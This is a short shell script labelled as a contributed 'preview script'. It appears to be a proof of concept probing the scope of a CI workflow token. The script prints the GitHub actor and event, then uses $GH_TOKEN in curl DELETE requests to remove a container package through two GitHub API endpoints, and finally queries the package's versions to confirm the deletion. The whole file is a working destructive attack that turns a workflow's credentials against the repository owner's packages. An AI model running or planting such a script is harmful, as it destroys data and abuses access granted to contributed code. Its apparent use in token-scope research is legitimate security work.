echo "PREVIEW_SCRIPT_RAN (contribution version 2)"
echo "AH2_ACTOR=$GITHUB_ACTOR AH2_EVENT=$GITHUB_EVENT_NAME"
PKG=prt-policy-scope-demo
D1=$(curl -s -o /tmp/d1.json -w "%{http_code}" -X DELETE -H "Authorization: Bearer $GH_TOKEN" "https://api.github.com/user/packages/container/$PKG")
echo "AH2_DELETE_PACKAGE /user=$D1 $(head -c 150 /tmp/d1.json | tr -d '\n')"
D2=$(curl -s -o /tmp/d2.json -w "%{http_code}" -X DELETE -H "Authorization: Bearer $GH_TOKEN" "https://api.github.com/users/famhy206/packages/container/$PKG")
echo "AH2_DELETE_PACKAGE /users=$D2 $(head -c 150 /tmp/d2.json | tr -d '\n')"
curl -s -o /tmp/v.json -w "AH2_LIST_AFTER=%{http_code}\n" -H "Authorization: Bearer $GH_TOKEN" "https://api.github.com/user/packages/container/$PKG/versions"
